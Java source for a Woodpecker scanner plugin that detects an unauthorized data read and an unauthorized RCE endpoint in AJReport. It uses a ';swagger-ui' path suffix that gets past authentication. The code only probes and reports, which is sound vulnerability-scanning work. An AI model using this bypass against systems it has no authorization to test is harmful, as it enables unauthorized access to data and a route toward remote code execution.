package me.gv7.woodpecker.plugin.pocs;

import me.gv7.woodpecker.plugin.*;
import me.gv7.woodpecker.requests.Requests;
import me.gv7.woodpecker.requests.Response;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.HashMap;
import java.util.Map;

/**
 * AJReport 漏洞检测插件
 * 检测未授权读取信息漏洞和未授权 RCE 漏洞
 */
public class AJReport_Poc implements IPoc {

    private static IPluginHelper pluginHelper;

    public static void setPluginHelper(IPluginHelper helper) {
        pluginHelper = helper;
    }

    @Override
    public IScanResult doVerify(ITarget target, IResultOutput resultOutput) throws Throwable {
        String rootAddress = target.getRootAddress();
        resultOutput.startPrintln("开始检测 AJReport 漏洞，目标地址：" + rootAddress);

        boolean unauthReadExists = false;
        boolean unauthRceExists = false;

        // 检测未授权读取信息漏洞
        unauthReadExists = checkUnauthorizedRead(rootAddress, resultOutput);
        // 检测未授权 RCE 漏洞
        unauthRceExists = checkUnauthorizedRce(rootAddress, resultOutput);

        // 构建并返回扫描结果
        IScanResult scanResult = pluginHelper.createScanResult();

        scanResult.setTarget(rootAddress);
        scanResult.setTime(new SimpleDateFormat("yyyy-MM-dd HH:mm:ss").format(new Date()));
        scanResult.setExists(unauthReadExists || unauthRceExists);

        if (unauthReadExists && unauthRceExists) {
            scanResult.setMsg("目标系统同时存在未授权读取信息漏洞和未授权 RCE 漏洞");
            resultOutput.successPrintln("漏洞确认：同时存在未授权读取信息漏洞和未授权 RCE 漏洞");
        } else if (unauthReadExists) {
            scanResult.setMsg("目标系统存在未授权读取信息漏洞");
            resultOutput.successPrintln("漏洞确认：未授权读取信息漏洞存在");
        } else if (unauthRceExists) {
            scanResult.setMsg("目标系统存在未授权 RCE 漏洞");
            resultOutput.successPrintln("漏洞确认：未授权 RCE 漏洞存在");
        } else {
            scanResult.setMsg("未检测到任何漏洞");
            resultOutput.failPrintln("未发现任何漏洞");
        }

        return scanResult;
    }

    /**
     * 检测未授权读取信息漏洞
     *
     * @param baseUrl       目标基础URL
     * @param resultOutput  输出对象
     * @return 漏洞是否存在
     */
    private boolean checkUnauthorizedRead(String baseUrl, IResultOutput resultOutput) {
        String url = baseUrl + "/accessAuthority/pageList;swagger-ui/?showMoreSearch=false&pageNumber=1&pageSize=10";
        try {
            Response<String> response = Requests.get(url).send().toTextResponse();
            if (response.body() != null && response.body().contains("操作成功")) {
                resultOutput.infoPrintln("未授权读取信息漏洞存在，接口：" + url);
                return true;
            } else {
                resultOutput.failPrintln("未授权读取信息漏洞不存在");
                return false;
            }
        } catch (Exception e) {
            resultOutput.errorPrintln("检测未授权读取信息漏洞时发生异常: " + e.getMessage());
            return false;
        }
    }

    /**
     * 检测未授权 RCE 漏洞
     *
     * @param baseUrl       目标基础URL
     * @param resultOutput  输出对象
     * @return 漏洞是否存在
     */
    private boolean checkUnauthorizedRce(String baseUrl, IResultOutput resultOutput) {
        String url = baseUrl + "/dataSetParam/verification;swagger-ui/";

        Map<String, String> headers = WoodpeckerPluginManager.HEADERS;

        try {
            Response<String> response = Requests.post(url)
                    .headers(headers)
                    .send()
                    .toTextResponse();
            if (response.body() != null && response.body().contains("Required request body")) {
                resultOutput.infoPrintln("未授权 RCE 漏洞存在，接口：" + url);
                return true;
            } else {
                resultOutput.failPrintln("未授权 RCE 漏洞不存在");
                return false;
            }
        } catch (Exception e) {
            resultOutput.errorPrintln("检测未授权 RCE 漏洞时发生异常: " + e.getMessage());
            return false;
        }
    }
}